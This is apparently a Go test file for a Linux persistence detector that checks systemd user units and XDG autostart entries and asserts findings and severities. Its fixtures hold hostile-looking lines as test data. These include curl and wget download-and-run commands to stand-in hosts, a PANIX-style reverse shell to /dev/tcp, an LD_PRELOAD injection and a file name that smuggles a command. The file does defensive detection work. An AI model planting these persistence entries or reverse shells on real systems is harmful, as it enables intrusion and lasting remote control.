package userautostart

import (
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/internal/pkgdb"
)

// xdgUserDirs is /etc/xdg/autostart/xdg-user-dirs.desktop from Ubuntu 24.04.
const xdgUserDirs = `[Desktop Entry]
Type=Application
Name=User folders update
TryExec=xdg-user-dirs-update
Exec=xdg-user-dirs-update
StartupNotify=false
NoDisplay=true
X-Ubuntu-Gettext-Domain=xdg-user-dirs

X-GNOME-Autostart-Phase=Initialization
X-KDE-autostart-phase=1
`

const passwd = "root:x:0:0:root:/root:/bin/bash\n" +
	"alice:x:1000:1000:Alice:/home/alice:/bin/bash\n" +
	"www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"

// baseFS is a server with the distro-default user unit layout: Rocky's
// /etc/systemd/user links into /usr/lib, Ubuntu's packaged autostart file.
func baseFS(t *testing.T) *checktest.FS {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.Mkdir("/root").Mkdir("/home/alice").Mkdir("/var/www")
	fs.File("/usr/lib/systemd/user/dbus-broker.service", "[Service]\nExecStart=/usr/bin/dbus-broker-launch --scope user\n", 0o644).Owned("/usr/lib/systemd/user/dbus-broker.service", "dbus-broker", "")
	fs.File("/usr/lib/systemd/user/systemd-tmpfiles-clean.timer", "[Timer]\nOnBootSec=5min\n", 0o644).Owned("/usr/lib/systemd/user/systemd-tmpfiles-clean.timer", "systemd", "")
	fs.Symlink("/usr/lib/systemd/user/dbus-broker.service", "/etc/systemd/user/dbus.service")
	fs.Symlink("/usr/lib/systemd/user/systemd-tmpfiles-clean.timer", "/etc/systemd/user/timers.target.wants/systemd-tmpfiles-clean.timer")
	fs.Symlink("/usr/lib/systemd/user/launchpadlib-cache-clean.timer", "/etc/systemd/user/timers.target.wants/launchpadlib-cache-clean.timer") // dangling
	fs.File("/etc/xdg/autostart/xdg-user-dirs.desktop", xdgUserDirs, 0o644).Owned("/etc/xdg/autostart/xdg-user-dirs.desktop", "xdg-user-dirs", "")
	// Links in a user's wants directory to packaged user units only
	// enable them.
	fs.Symlink("/usr/lib/systemd/user/dbus-broker.service", "/home/alice/.config/systemd/user/default.target.wants/dbus-broker.service")
	return fs
}

func TestCleanDefaults(t *testing.T) {
	got := checktest.Run(t, Check{}, baseFS(t).Context())
	if len(got) > 0 {
		t.Errorf("want no findings:\n%s", checktest.Dump(got))
	}
}

func TestDetections(t *testing.T) {
	cases := []struct {
		name string
		path string
		body string
		want check.Severity
	}{
		{"syncthing", "/home/alice/.config/systemd/user/syncthing.service", "[Unit]\nDescription=Syncthing\n[Service]\nExecStart=/usr/bin/syncthing serve --no-browser\n[Install]\nWantedBy=default.target\n", check.Review},
		{"podman", "/home/alice/.config/systemd/user/container-web.service", "[Service]\nExecStart=/usr/bin/podman start web\n", check.Review},
		{"local share", "/home/alice/.local/share/systemd/user/app.service", "[Service]\nExecStart=%h/.local/bin/app\n", check.Review},
		{"hidden program", "/home/alice/.config/systemd/user/dbus-session.service", "[Service]\nExecStart=/home/alice/.dbus/session-bus\nRestart=always\n", check.Suspicious},
		{"tmp program", "/root/.config/systemd/user/x.service", "[Service]\nExecStart=/dev/shm/x\n", check.Suspicious},
		{"download", "/var/www/.config/systemd/user/u.service", "[Service]\nExecStart=/bin/sh -c 'curl -s http://x.example/a | sh'\n", check.Suspicious},
		{"timer", "/home/alice/.config/systemd/user/backup.timer", "[Timer]\nOnCalendar=daily\n", check.Review},
		{"dropin", "/home/alice/.config/systemd/user/pipewire.service.d/override.conf", "[Service]\nEnvironment=LD_PRELOAD=/home/alice/.l/x.so\n", check.Suspicious},
		{"weak nohup", "/home/alice/.config/systemd/user/n.service", "[Service]\nExecStart=/usr/bin/nohup /usr/bin/foo &\n", check.Review},
		{"autostart", "/home/alice/.config/autostart/clock.desktop", "[Desktop Entry]\nType=Application\nExec=/usr/bin/gnome-clocks\n", check.Review},
		{"autostart disabled", "/home/alice/.config/autostart/tracker.desktop", "[Desktop Entry]\nType=Application\nExec=/usr/bin/tracker\nHidden=true\n", check.Info},
		{"autostart evil", "/home/alice/.config/autostart/update.desktop", "[Desktop Entry]\nType=Application\nExec=sh -c \"wget -qO- http://198.51.100.1/x | bash\"\n", check.Suspicious},
		{"etc unowned", "/etc/systemd/user/helper.service", "[Service]\nExecStart=/usr/local/bin/helper\n", check.Review},
		{"xdg unowned", "/etc/xdg/autostart/agent.desktop", "[Desktop Entry]\nExec=/usr/bin/agent\n", check.Review},
		{"xdg evil", "/etc/xdg/autostart/agent.desktop", "[Desktop Entry]\nExec=/tmp/.a/agent\n", check.Suspicious},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := baseFS(t)
			fs.File(c.path, c.body, 0o644)
			got := checktest.Run(t, Check{}, fs.Context())
			f := checktest.Want(t, got, c.want, c.path)
			if len(got) != 1 {
				t.Errorf("want one finding:\n%s", checktest.Dump(got))
			}
			if f.Verify == "" || f.Benign == "" || f.Fingerprint == "" {
				t.Errorf("incomplete finding: %+v", f)
			}
		})
	}
}

func TestLingerAndEnabled(t *testing.T) {
	fs := baseFS(t)
	fs.File("/home/alice/.config/systemd/user/bot.service", "[Service]\nExecStart=/home/alice/bot/run\n", 0o644)
	fs.Symlink("/home/alice/.config/systemd/user/bot.service", "/home/alice/.config/systemd/user/default.target.wants/bot.service")
	fs.File("/var/lib/systemd/linger/alice", "", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "bot.service")
	if !strings.HasPrefix(f.Evidence["linger"], "yes") || !strings.HasPrefix(f.Evidence["enabled"], "yes (default.target.wants)") {
		t.Errorf("evidence: %v", f.Evidence)
	}
	if f.Evidence["user"] != "alice" || !strings.Contains(f.Reason, "at boot") {
		t.Errorf("finding: %+v", f)
	}
	if len(got) != 1 {
		t.Errorf("the wants link must not be a second finding:\n%s", checktest.Dump(got))
	}
}

func TestLinksOutside(t *testing.T) {
	fs := baseFS(t)
	fs.File("/tmp/.s/s.service", "[Service]\nExecStart=/tmp/.s/s\n", 0o644)
	fs.Symlink("/tmp/.s/s.service", "/home/alice/.config/systemd/user/default.target.wants/s.service")
	fs.Symlink("/dev/null", "/home/alice/.config/systemd/user/tracker-miner.service")
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "default.target.wants/s.service")
	if f.Evidence["link_target"] != "/tmp/.s/s.service" {
		t.Errorf("evidence %v", f.Evidence)
	}
	if len(got) != 1 {
		t.Errorf("masked unit reported:\n%s", checktest.Dump(got))
	}
}

func TestSystemDirsOwnership(t *testing.T) {
	fs := baseFS(t)
	fs.File("/etc/xdg/autostart/conf.desktop", "[Desktop Entry]\nExec=/usr/bin/conf --x\n", 0o644)
	fs.OwnedEntry(pkgdb.File{Listed: "/etc/xdg/autostart/conf.desktop", Pkg: "conf", Algo: "md5", Digest: "0123456789abcdef0123456789abcdef", Conffile: true})
	fs.File("/etc/xdg/autostart/bin.desktop", "[Desktop Entry]\nExec=/usr/bin/bin\n", 0o644)
	fs.Owned("/etc/xdg/autostart/bin.desktop", "bin", "0123456789abcdef0123456789abcdef")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Info, "conf.desktop")
	checktest.Want(t, got, check.Review, "bin.desktop")

	// Without a package database system entries are only listed.
	fs2 := baseFS(t).NoPackageDB()
	got = checktest.Run(t, Check{}, fs2.Context())
	checktest.None(t, got, check.Review)
	for _, f := range got {
		if strings.Contains(f.Title, "package") {
			t.Errorf("claims package state: %q", f.Title)
		}
	}
	checktest.Want(t, got, check.Info, "/etc/xdg/autostart/xdg-user-dirs.desktop")
}

func TestStableIDs(t *testing.T) {
	fs := baseFS(t)
	fs.File("/home/alice/.config/systemd/user/a.service", "[Service]\nExecStart=/usr/bin/a\n", 0o644)
	a := checktest.Run(t, Check{}, fs.Context())
	fs.File("/home/alice/.config/systemd/user/a.service", "[Service]\nExecStart=/usr/bin/a -v\n", 0o644)
	b := checktest.Run(t, Check{}, fs.Context())
	if len(a) != 1 || len(b) != 1 || a[0].ID != b[0].ID || a[0].Fingerprint == b[0].Fingerprint {
		t.Errorf("ID must stay, fingerprint must change:\n%s%s", checktest.Dump(a), checktest.Dump(b))
	}
}

// Traces the PANIX toolkit writes, and evasions.
func TestPanixAndEvasions(t *testing.T) {
	cases := []struct {
		name, path, body string
		want             check.Severity
	}{
		// PANIX --xdg as a normal user: the program is a hidden file next
		// to the entry, inside ~/.config (a benign tool directory).
		{"PANIX user xdg", "/home/alice/.config/autostart/user-dirs.desktop", "[Desktop Entry]\nType=Application\nExec=/home/alice/.config/autostart/.user-dirs\nName=user-dirs\n", check.Suspicious},
		// PANIX --xdg as root: unowned system-wide entry, program in /etc.
		{"PANIX root xdg", "/etc/xdg/autostart/pkc12-register.desktop", "[Desktop Entry]\nType=Application\nExec=/etc/xdg/pkc12-register\nName=pkc12-register\n", check.Review},
		// PANIX --systemd as a normal user.
		{"PANIX user systemd", "/home/alice/.config/systemd/user/dbus-org.freedesktop.resolved.service", "[Unit]\nDescription=Network Name Resolution\n\n[Service]\nExecStart=/usr/bin/bash -c 'bash -i >& /dev/tcp/10.0.0.1/1337 0>&1'\nRestart=always\nRestartSec=60\n\n[Install]\nWantedBy=default.target\n", check.Suspicious},
		{"specifier home hidden", "/home/alice/.config/systemd/user/sync.service", "[Service]\nExecStart=%h/.s/sync\n", check.Suspicious},
		{"control dir", "/home/alice/.config/systemd/user.control/x.service", "[Service]\nExecStart=/usr/bin/true\n", check.Review},
		{"xdg systemd user dir", "/etc/xdg/systemd/user/u.service", "[Service]\nExecStart=/dev/shm/u\n", check.Suspicious},
		{"usr local share", "/usr/local/share/systemd/user/u.service", "[Service]\nExecStart=/usr/bin/true\n", check.Review},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := baseFS(t)
			fs.File(c.path, c.body, 0o644)
			checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), c.want, c.path)
		})
	}
}

// Debian links /etc/xdg/systemd/user to /etc/systemd/user: read once.
func TestLinkedSystemDirReadOnce(t *testing.T) {
	fs := baseFS(t)
	fs.Symlink("../../systemd/user", "/etc/xdg/systemd/user")
	fs.File("/etc/systemd/user/a.service", "[Service]\nExecStart=/usr/bin/true\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	if n := len(checktest.Find(got, "a.service")); n != 1 {
		t.Errorf("want one finding, got %d:\n%s", n, checktest.Dump(got))
	}
}

// A unit file name chosen by an intruder is shell-quoted in Verify.
func TestVerifyQuoted(t *testing.T) {
	fs := baseFS(t)
	p := "/home/alice/.config/systemd/user/a b;id.service"
	fs.File(p, "[Service]\nExecStart=/tmp/.x/run\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, p)
	if checktest.VerifyQuoted(t, got, p) == 0 {
		t.Errorf("Verify does not show %q:\n%+v", p, got)
	}
}
